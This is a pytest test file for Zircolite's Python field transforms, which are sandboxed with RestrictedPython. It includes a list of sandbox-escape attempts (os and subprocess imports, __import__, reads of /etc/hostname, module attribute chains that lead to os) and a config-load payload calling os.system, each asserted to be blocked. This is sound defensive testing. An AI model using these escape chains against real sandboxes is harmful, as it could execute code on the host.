"""
Comprehensive tests for field transforms in Zircolite.

Tests cover:
- Transform function execution via RestrictedPython
- Source condition filtering (transforms only applied to specific input types)
- Transform with alias (creates new field) vs without alias (modifies original)
- Multiple transforms on same field
- Transform error handling
- RestrictedPython security (dangerous code blocked)
- Built-in transform functions (hex decoding, base64, regex)
- Edge cases (empty values, None, special characters)
- Caching behavior
"""

import argparse
import json
import re
import sqlite3
import symtable
from argparse import Namespace
from pathlib import Path

import pytest
import yaml

from zircolite import streaming
from zircolite.config import ProcessingConfig
from zircolite.streaming import _RESTRICTED_BUILTINS, StreamingEventProcessor

# =============================================================================
# Test Fixtures
# =============================================================================

@pytest.fixture
def field_mappings_multi_transforms():
    """Field mappings with multiple transforms for testing."""
    return {
        "exclusions": ["xmlns"],
        "useless": [None],
        "mappings": {
            "Event.System.EventID": "EventID",
            "Event.EventData.CommandLine": "CommandLine",
        },
        "alias": {},
        "split": {},
        "transforms_enabled": True,
        "transforms": {
            # Transform that modifies original value (alias=false)
            "proctitle": [{
                "info": "Proctitle HEX to ASCII",
                "type": "python",
                "code": "def transform(param):\n    return base64.b16decode(param, casefold=True).decode('ascii').replace('\\x00',' ')",
                "alias": False,
                "alias_name": "",
                "source_condition": ["auditd_input"],
                "enabled": True
            }],
            # Transform that creates alias (alias=true)
            "CommandLine": [{
                "info": "Uppercase CommandLine",
                "type": "python",
                "code": "def transform(param):\n    return param.upper()",
                "alias": True,
                "alias_name": "CommandLine_Upper",
                "source_condition": ["evtx_input", "json_input"],
                "enabled": True
            }],
            # Multiple transforms on same field
            "TestField": [
                {
                    "info": "First transform - uppercase",
                    "type": "python",
                    "code": "def transform(param):\n    return param.upper()",
                    "alias": True,
                    "alias_name": "TestField_Upper",
                    "source_condition": ["evtx_input", "json_input", "auditd_input"],
                    "enabled": True
                },
                {
                    "info": "Second transform - lowercase",
                    "type": "python",
                    "code": "def transform(param):\n    return param.lower()",
                    "alias": True,
                    "alias_name": "TestField_Lower",
                    "source_condition": ["evtx_input", "json_input", "auditd_input"],
                    "enabled": True
                }
            ],
            # Disabled transform
            "DisabledField": [{
                "info": "This should not run",
                "type": "python",
                "code": "def transform(param):\n    return 'SHOULD_NOT_APPEAR'",
                "alias": True,
                "alias_name": "DisabledField_Alias",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": False
            }]
        }
    }


@pytest.fixture
def field_mappings_security_test():
    """Field mappings with potentially dangerous transforms for security testing."""
    return {
        "exclusions": [],
        "useless": [None],
        "mappings": {},
        "alias": {},
        "split": {},
        "transforms_enabled": True,
        "transforms": {
            # Attempt to import os (should be blocked)
            "DangerousField1": [{
                "info": "Attempt to import os",
                "type": "python",
                "code": "def transform(param):\n    import os\n    return os.getcwd()",
                "alias": True,
                "alias_name": "Dangerous1_Result",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }],
            # Attempt to access __builtins__ (should be blocked)
            "DangerousField2": [{
                "info": "Attempt to access builtins",
                "type": "python",
                "code": "def transform(param):\n    return str(__builtins__)",
                "alias": True,
                "alias_name": "Dangerous2_Result",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }],
            # Attempt to use eval (should be blocked or limited)
            "DangerousField3": [{
                "info": "Attempt to use eval",
                "type": "python",
                "code": "def transform(param):\n    return eval('1+1')",
                "alias": True,
                "alias_name": "Dangerous3_Result",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }]
        }
    }


@pytest.fixture
def field_mappings_builtin_functions():
    """Field mappings using built-in functions available in RestrictedPython."""
    return {
        "exclusions": [],
        "useless": [None],
        "mappings": {},
        "alias": {},
        "split": {},
        "transforms_enabled": True,
        "transforms": {
            # Using base64 (available in builtins)
            "Base64Field": [{
                "info": "Base64 decode",
                "type": "python",
                "code": "def transform(param):\n    import base64\n    try:\n        return base64.b64decode(param).decode('utf-8')\n    except:\n        return param",
                "alias": True,
                "alias_name": "Base64_Decoded",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }],
            # Using re (regex)
            "RegexField": [{
                "info": "Extract IP address",
                "type": "python",
                "code": "def transform(param):\n    import re\n    match = re.search(r'(\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3})', param)\n    return match.group(1) if match else ''",
                "alias": True,
                "alias_name": "Extracted_IP",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }],
            # String manipulation
            "StringField": [{
                "info": "String split and join",
                "type": "python",
                "code": "def transform(param):\n    parts = param.split(',')\n    return '|'.join(parts)",
                "alias": True,
                "alias_name": "String_Transformed",
                "source_condition": ["evtx_input", "json_input", "auditd_input"],
                "enabled": True
            }]
        }
    }


@pytest.fixture
def field_mappings_file_multi(tmp_path, field_mappings_multi_transforms):
    """Create a temporary field mappings JSON file with multiple transforms."""
    config_file = tmp_path / "fieldMappings_multi.json"
    config_file.write_text(json.dumps(field_mappings_multi_transforms))
    return str(config_file)


@pytest.fixture
def field_mappings_file_security(tmp_path, field_mappings_security_test):
    """Create a temporary field mappings JSON file for security tests."""
    config_file = tmp_path / "fieldMappings_security.json"
    config_file.write_text(json.dumps(field_mappings_security_test))
    return str(config_file)


@pytest.fixture
def field_mappings_file_builtins(tmp_path, field_mappings_builtin_functions):
    """Create a temporary field mappings JSON file with builtin functions."""
    config_file = tmp_path / "fieldMappings_builtins.json"
    config_file.write_text(json.dumps(field_mappings_builtin_functions))
    return str(config_file)


@pytest.fixture
def args_config_evtx_input():
    """Args config for EVTX input type."""
    return Namespace(
        evtx_input=True, json_input=False, auditd_input=False,
        json_array_input=False, csv_input=False, xml_input=False,
        sysmon_linux_input=False, evtxtract_input=False, db_input=False
    )


@pytest.fixture
def args_config_json_input():
    """Args config for JSON input type."""
    return Namespace(
        evtx_input=False, json_input=True, auditd_input=False,
        json_array_input=False, csv_input=False, xml_input=False,
        sysmon_linux_input=False, evtxtract_input=False, db_input=False
    )


@pytest.fixture
def args_config_auditd_input():
    """Args config for Auditd input type."""
    return Namespace(
        evtx_input=False, json_input=False, auditd_input=True,
        json_array_input=False, csv_input=False, xml_input=False,
        sysmon_linux_input=False, evtxtract_input=False, db_input=False
    )


# =============================================================================
# Test Classes
# =============================================================================

class TestTransformValueExecution:
    """Tests for basic transform value execution."""

    def test_simple_string_transform(self, field_mappings_file_multi, test_logger, args_config_evtx_input):
        """Test simple string transformation."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_evtx_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    return param.upper()",
            "hello world"
        )
        assert result == "HELLO WORLD"

    def test_transform_with_numeric_input(self, field_mappings_file_multi, test_logger, args_config_evtx_input):
        """Test transform with numeric input converted to string."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_evtx_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    return str(param) + '_suffix'",
            12345
        )
        assert result == "12345_suffix"

    def test_transform_empty_string(self, field_mappings_file_multi, test_logger, args_config_evtx_input):
        """Test transform with empty string input."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_evtx_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    return 'empty' if param == '' else param",
            ""
        )
        assert result == "empty"

    def test_transform_returns_original_on_error(self, field_mappings_file_multi, test_logger, args_config_evtx_input):
        """Test that transform returns original value on error."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_evtx_input,
            logger=test_logger
        )

        # This code will raise an exception (division by zero)
        result = processor._transform_value(
            "def transform(param):\n    return 1/0",
            "original_value"
        )
        assert result == "original_value"

    def test_transform_with_invalid_syntax_returns_original(self, field_mappings_file_multi, test_logger, args_config_evtx_input):
        """Test that invalid Python syntax returns original value."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_evtx_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param:\n    return param",  # Missing closing paren
            "original_value"
        )
        assert result == "original_value"


def make_args_config(input_type="json_input"):
    """Create a complete args config for testing.

    Args:
        input_type: One of "evtx_input", "json_input", "auditd_input", etc.
    """
    args = Namespace(
        evtx_input=False,
        json_input=False,
        auditd_input=False,
        json_array_input=False,
        csv_input=False,
        xml_input=False,
        sysmon_linux_input=False,
        evtxtract_input=False,
        db_input=False
    )
    setattr(args, input_type, True)
    return args


class TestTransformSourceCondition:
    """Tests for source condition filtering."""

    def test_transform_applies_only_to_matching_source(self, tmp_path, test_logger):
        """Test that transforms only apply to specified source conditions."""
        # Create config with transform only for auditd_input
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "TestField": [{
                    "info": "Only for auditd",
                    "type": "python",
                    "code": "def transform(param):\n    return 'TRANSFORMED'",
                    "alias": False,
                    "alias_name": "",
                    "source_condition": ["auditd_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        # Test with evtx_input - should NOT transform
        args_evtx = make_args_config("evtx_input")
        processor_evtx = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args_evtx,
            logger=test_logger
        )
        assert processor_evtx.chosen_input == "evtx_input"

        # Test with auditd_input - should transform
        args_auditd = make_args_config("auditd_input")
        processor_auditd = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args_auditd,
            logger=test_logger
        )
        assert processor_auditd.chosen_input == "auditd_input"


class TestTransformAlias:
    """Tests for transform alias functionality."""

    def test_transform_alias_true_creates_new_field(self, tmp_path, test_logger):
        """Test that alias=true creates a new field without modifying original."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "SourceField": [{
                    "info": "Create alias",
                    "type": "python",
                    "code": "def transform(param):\n    return param.upper()",
                    "alias": True,
                    "alias_name": "SourceField_Alias",
                    "source_condition": ["json_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        # Create test JSON file
        event = {"SourceField": "hello"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        events = list(processor.stream_json_events(str(json_file)))

        if events:
            first_event = events[0]
            # Original should be unchanged
            assert first_event.get("SourceField") == "hello"
            # Alias should have transformed value
            assert first_event.get("SourceField_Alias") == "HELLO"

    def test_transform_alias_false_modifies_original(self, tmp_path, test_logger):
        """Test that alias=false modifies the original field value."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "SourceField": [{
                    "info": "Modify original",
                    "type": "python",
                    "code": "def transform(param):\n    return param.upper()",
                    "alias": False,
                    "alias_name": "",
                    "source_condition": ["json_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        # Create test JSON file
        event = {"SourceField": "hello"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        events = list(processor.stream_json_events(str(json_file)))

        if events:
            first_event = events[0]
            # Original should be modified
            assert first_event.get("SourceField") == "HELLO"


class TestMultipleTransforms:
    """Tests for multiple transforms on the same field."""

    def test_multiple_transforms_same_field(self, tmp_path, test_logger):
        """Test that multiple transforms on same field all execute."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "MultiField": [
                    {
                        "info": "First - uppercase",
                        "type": "python",
                        "code": "def transform(param):\n    return param.upper()",
                        "alias": True,
                        "alias_name": "MultiField_Upper",
                        "source_condition": ["json_input"],
                        "enabled": True
                    },
                    {
                        "info": "Second - lowercase",
                        "type": "python",
                        "code": "def transform(param):\n    return param.lower()",
                        "alias": True,
                        "alias_name": "MultiField_Lower",
                        "source_condition": ["json_input"],
                        "enabled": True
                    },
                    {
                        "info": "Third - length",
                        "type": "python",
                        "code": "def transform(param):\n    return str(len(param))",
                        "alias": True,
                        "alias_name": "MultiField_Length",
                        "source_condition": ["json_input"],
                        "enabled": True
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"MultiField": "HeLLo"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        events = list(processor.stream_json_events(str(json_file)))

        if events:
            first_event = events[0]
            assert first_event.get("MultiField") == "HeLLo"
            assert first_event.get("MultiField_Upper") == "HELLO"
            assert first_event.get("MultiField_Lower") == "hello"
            assert first_event.get("MultiField_Length") == "5"


class TestDisabledTransforms:
    """Tests for disabled transforms."""

    def test_disabled_transform_not_executed(self, tmp_path, test_logger):
        """Test that disabled transforms are not executed."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "TestField": [{
                    "info": "Disabled transform",
                    "type": "python",
                    "code": "def transform(param):\n    return 'SHOULD_NOT_APPEAR'",
                    "alias": True,
                    "alias_name": "TestField_Disabled",
                    "source_condition": ["json_input"],
                    "enabled": False
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"TestField": "original"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        events = list(processor.stream_json_events(str(json_file)))

        if events:
            first_event = events[0]
            assert first_event.get("TestField") == "original"
            assert "TestField_Disabled" not in first_event

    def test_transforms_enabled_false_skips_all(self, tmp_path, test_logger):
        """Test that transforms_enabled=false skips all transforms."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": False,  # Global disable
            "transforms": {
                "TestField": [{
                    "info": "Should not run",
                    "type": "python",
                    "code": "def transform(param):\n    return 'SHOULD_NOT_APPEAR'",
                    "alias": True,
                    "alias_name": "TestField_Result",
                    "source_condition": ["json_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"TestField": "original"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        events = list(processor.stream_json_events(str(json_file)))

        if events:
            first_event = events[0]
            assert first_event.get("TestField") == "original"
            assert "TestField_Result" not in first_event


SANDBOX_ESCAPES = {
    "import_os": "def transform(param):\n    import os\n    return os.getcwd()",
    "import_subprocess": "def transform(param):\n    import subprocess\n    return 'imported'",
    "from_import": "def transform(param):\n    from os import path\n    return 'imported'",
    "dunder_import": "def transform(param):\n    return __import__('os').getcwd()",
    "open": "def transform(param):\n    return open('/etc/hostname').read()",
    "re_enum_sys": "def transform(param):\n    return re.enum.sys.modules['os'].getcwd()",
    "re_enum_builtins": "def transform(param):\n    return re.enum.bltns.open('/etc/hostname').read()",
    "imported_re_enum_sys": "def transform(param):\n    import re\n    return re.enum.sys.modules['os'].getcwd()",
    "base64_re": "def transform(param):\n    return base64.re.search('t', param).group(0)",
    "base64_binascii": "def transform(param):\n    return base64.binascii.hexlify(b'x').decode()",
    "chardet_submodule": "def transform(param):\n    return str(chardet.charsetprober.logging.os.getcwd())",
    "module_write": "def transform(param):\n    re.search = len\n    return 'patched'",
    "random_module": "def transform(param):\n    return str(random.random())",
    "whrandom_module": "def transform(param):\n    return str(whrandom.random())",
}


class TestRestrictedPythonSecurity:
    """Transform code from a config must not reach the host.

    A transform that fails returns the original value, so each escape is
    asserted twice: the value comes back unchanged and the code is recorded as
    failed -- a transform that merely returned its input would pass the first.
    RestrictedPython's ``safer_getattr`` yields None for a missing attribute,
    so each chain ends in a call or subscript that fails on None.
    """

    @pytest.fixture
    def processor(self, field_mappings_file_security, test_logger, args_config_json_input):
        return StreamingEventProcessor(
            config_file=field_mappings_file_security,
            args_config=args_config_json_input,
            logger=test_logger
        )

    @pytest.mark.parametrize("name", sorted(SANDBOX_ESCAPES))
    def test_escape_is_blocked(self, processor, name):
        code = SANDBOX_ESCAPES[name]
        assert processor._transform_value(code, "test") == "test"
        assert code in processor._failed_transforms

    def test_sandbox_modules_stay_intact_after_write_attempt(self, processor):
        processor._transform_value(SANDBOX_ESCAPES["module_write"], "test")
        assert processor._transform_value(
            "def transform(param):\n    return re.search('b+', param).group(0)", "abbbc"
        ) == "bbb"

    @pytest.mark.parametrize("module", ["re", "base64", "math", "chardet"])
    def test_allowed_imports_work(self, processor, module):
        code = f"def transform(param):\n    import {module}\n    return str({module} is not None)"
        assert processor._transform_value(code, "test") == "True"
        assert code not in processor._failed_transforms

    def test_allowed_modules_keep_their_functions(self, processor):
        code = (
            "def transform(param):\n"
            "    import re\n"
            "    raw = base64.b64decode(param)\n"
            "    enc = chardet.detect(raw).get('encoding')\n"
            "    word = re.sub(r'\\s+', '_', raw.decode(enc), flags=re.IGNORECASE)\n"
            "    return word + ':' + str(int(math.log2(8)))\n"
        )
        assert processor._transform_value(code, "aGVsbG8gd29ybGQ=") == "hello_world:3"

    def test_module_level_code_runs_sandboxed_at_config_load(
        self, tmp_path, test_logger, args_config_json_input
    ):
        """The load-time path: every applicable transform is exec'd while the config
        loads, before any event is read, so a payload needs no matching event."""
        marker = tmp_path / "pwned"
        code = (
            f"import os\nos.system({'touch ' + str(marker)!r})\n"
            "def transform(param):\n    return param"
        )
        config = {
            "exclusions": [], "useless": [None], "mappings": {}, "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms": {"CommandLine": [{
                "info": "top-level payload", "type": "python", "code": code,
                "alias": True, "alias_name": "CommandLine_x",
                "source_condition": ["json_input"], "enabled": True,
            }]},
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args_config_json_input, logger=test_logger
        )
        assert not marker.exists()
        assert code in processor._failed_transforms

    def test_global_writes_do_not_leak_between_transforms(self, processor):
        first = "counter = 41\ndef transform(param):\n    return str(counter)"
        second = "def transform(param):\n    return str(counter)"
        assert processor._transform_value(first, "x") == "41"
        assert processor._transform_value(second, "x") == "x"

    def test_no_attribute_chain_reaches_the_host(self):
        """Walk every attribute chain ``safer_getattr`` allows from the sandbox's
        builtins; none may reach a module or an unguarded builtin."""
        import builtins
        import types

        from RestrictedPython.Utilities import _AttributeDelegator

        from zircolite.streaming import _RESTRICTED_BUILTINS

        forbidden = {id(f) for f in (builtins.open, builtins.eval, builtins.exec,
                                     builtins.compile, builtins.__import__, builtins.getattr,
                                     builtins.vars, builtins.globals)}

        def public_attrs(obj):
            # RestrictedPython's ``string`` forwards lookups to the real module
            # through __getattr__, so dir() on it would show none of them.
            if isinstance(obj, _AttributeDelegator):
                target = vars(obj)["_AttributeDelegator__mod"]
                excluded = vars(obj)["_AttributeDelegator__excludes"]
                return [(a, getattr(target, a)) for a in dir(target)
                        if not a.startswith("_") and a not in excluded]
            found = []
            for attr in dir(obj):
                if attr.startswith("_"):
                    continue
                try:
                    found.append((attr, getattr(obj, attr)))
                except Exception:
                    continue
            return found

        frontier = [(name, obj) for name, obj in _RESTRICTED_BUILTINS.items()
                    if not name.startswith("_")]
        hits = []
        for _ in range(4):
            next_frontier = []
            for path, obj in frontier:
                if isinstance(obj, types.ModuleType) or id(obj) in forbidden:
                    hits.append(path)
                    continue
                if isinstance(obj, (str, bytes, int, float, bool, type(None))):
                    continue
                next_frontier += [(f"{path}.{attr}", value) for attr, value in public_attrs(obj)]
            frontier = next_frontier
        assert hits == []

    def test_dunder_access_restricted(self, field_mappings_file_security, test_logger, args_config_json_input):
        """Test that dunder attribute access is restricted by RestrictedPython."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_security,
            args_config=args_config_json_input,
            logger=test_logger
        )

        # RestrictedPython should block direct __class__ access
        result = processor._transform_value(
            "def transform(param):\n    return param.__class__.__name__",
            "test"
        )
        # Should return original on error due to restricted attribute access
        assert result == "test"

    def test_exec_not_available(self, field_mappings_file_security, test_logger, args_config_json_input):
        """Test that exec is not available in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_security,
            args_config=args_config_json_input,
            logger=test_logger
        )

        # exec should not be available or should fail
        result = processor._transform_value(
            "def transform(param):\n    exec('x = 1')\n    return str(x)",
            "test"
        )
        # Should return original value on error
        assert result == "test"


class TestBuiltinFunctions:
    """Tests for built-in functions available in transforms."""

    def test_base64_decode_available(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that base64 module is available in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    import base64\n    return base64.b64decode(param).decode('utf-8')",
            "SGVsbG8gV29ybGQ="  # "Hello World" in base64
        )
        assert result == "Hello World"

    def test_re_module_available(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that re (regex) module is available in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    import re\n    match = re.search(r'(\\d+)', param)\n    return match.group(1) if match else ''",
            "Event ID: 4624"
        )
        assert result == "4624"

    def test_chardet_available(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that chardet module is available in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    import chardet\n    return str(isinstance(chardet.detect(b'hello'), dict))",
            "test"
        )
        assert result == "True"

    def test_string_methods_work(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that string methods work in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )

        # Test split and join
        result = processor._transform_value(
            "def transform(param):\n    parts = param.split(',')\n    return '|'.join(parts)",
            "a,b,c"
        )
        assert result == "a|b|c"

        # Test strip
        result = processor._transform_value(
            "def transform(param):\n    return param.strip()",
            "  hello  "
        )
        assert result == "hello"

        # Test replace
        result = processor._transform_value(
            "def transform(param):\n    return param.replace('old', 'new')",
            "old value"
        )
        assert result == "new value"


class TestRestrictedPythonExtendedGuards:
    """Tests for _write_, _inplacevar_, and math module guards in RestrictedPython."""

    def test_dict_assignment_allowed(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that dict[key] = value works in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        result = processor._transform_value(
            "def transform(param):\n"
            "    d = {}\n"
            "    d['key'] = 'value'\n"
            "    return d['key']",
            "test"
        )
        assert result == "value"

    def test_list_assignment_allowed(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that list[index] = value works in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        result = processor._transform_value(
            "def transform(param):\n"
            "    items = ['a', 'b', 'c']\n"
            "    items[1] = 'x'\n"
            "    return ''.join(items)",
            "test"
        )
        assert result == "axc"

    def test_augmented_assignment_allowed(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that += and -= work in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        result = processor._transform_value(
            "def transform(param):\n"
            "    x = 10\n"
            "    x += 5\n"
            "    x -= 3\n"
            "    return str(x)",
            "test"
        )
        assert result == "12"

    def test_string_augmented_concat(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that string += works in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        result = processor._transform_value(
            "def transform(param):\n"
            "    s = 'hello'\n"
            "    s += ' world'\n"
            "    return s",
            "test"
        )
        assert result == "hello world"

    def test_math_module_available(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that math module is available in transforms."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        result = processor._transform_value(
            "def transform(param):\n"
            "    return str(round(math.log2(8), 1))",
            "test"
        )
        assert result == "3.0"

    def test_write_to_unsafe_type_blocked(self, field_mappings_file_builtins, test_logger, args_config_json_input):
        """Test that writing to non-container types is blocked."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_builtins,
            args_config=args_config_json_input,
            logger=test_logger
        )
        # Attempt to set an attribute on a custom object should fail
        result = processor._transform_value(
            "def transform(param):\n"
            "    class Foo: pass\n"
            "    f = Foo()\n"
            "    f.x = 1\n"
            "    return str(f.x)",
            "original"
        )
        # Should return original value because attribute write is blocked
        assert result == "original"


class TestExternalFileTransforms:
    """Tests for loading transforms from external .py files (type: python_file)."""

    def test_python_file_transform_loads_and_executes(self, tmp_path, test_logger):
        """Test that type: python_file loads code from an external file."""
        # Create a transform file
        transforms_dir = tmp_path / "transforms"
        transforms_dir.mkdir()
        transform_file = transforms_dir / "my_upper.py"
        transform_file.write_text("def transform(param):\n    return param.upper()\n")

        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms_dir": "transforms/",
            "transforms": {
                "TestField": [{
                    "info": "Uppercase",
                    "type": "python_file",
                    "file": "my_upper.py",
                    "alias": True,
                    "alias_name": "TestField_Upper",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        # The code should have been loaded from the file
        assert processor.transforms["TestField"][0]["code"] == "def transform(param):\n    return param.upper()\n"
        # And execution should work
        result = processor._transform_value(processor.transforms["TestField"][0]["code"], "hello")
        assert result == "HELLO"

    def test_python_file_missing_falls_back(self, tmp_path, test_logger):
        """Test that a missing transform file logs error and uses passthrough."""
        transforms_dir = tmp_path / "transforms"
        transforms_dir.mkdir()

        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms_dir": "transforms/",
            "transforms": {
                "TestField": [{
                    "info": "Missing",
                    "type": "python_file",
                    "file": "does_not_exist.py",
                    "alias": True,
                    "alias_name": "TestField_Missing",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        # Should fall back to passthrough
        result = processor._transform_value(processor.transforms["TestField"][0]["code"], "hello")
        assert result == "hello"

    def test_inline_python_still_works(self, tmp_path, test_logger):
        """Test that type: python with inline code still works (backward compat)."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms": {
                "TestField": [{
                    "info": "Inline",
                    "type": "python",
                    "code": "def transform(param):\n    return param.lower()",
                    "alias": True,
                    "alias_name": "TestField_Lower",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        result = processor._transform_value(processor.transforms["TestField"][0]["code"], "HELLO")
        assert result == "hello"

    def test_mixed_inline_and_file_transforms(self, tmp_path, test_logger):
        """Test inline and file-based transforms coexist on the same field."""
        transforms_dir = tmp_path / "transforms"
        transforms_dir.mkdir()
        transform_file = transforms_dir / "reverse.py"
        transform_file.write_text("def transform(param):\n    return param[::-1]\n")

        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms_dir": "transforms/",
            "transforms": {
                "TestField": [
                    {
                        "info": "Inline upper",
                        "type": "python",
                        "code": "def transform(param):\n    return param.upper()",
                        "alias": True,
                        "alias_name": "TestField_Upper",
                        "source_condition": ["json_input"]
                    },
                    {
                        "info": "File reverse",
                        "type": "python_file",
                        "file": "reverse.py",
                        "alias": True,
                        "alias_name": "TestField_Reverse",
                        "source_condition": ["json_input"]
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        transforms_list = processor.transforms["TestField"]
        # Inline
        assert processor._transform_value(transforms_list[0]["code"], "hello") == "HELLO"
        # External file
        assert processor._transform_value(transforms_list[1]["code"], "hello") == "olleh"

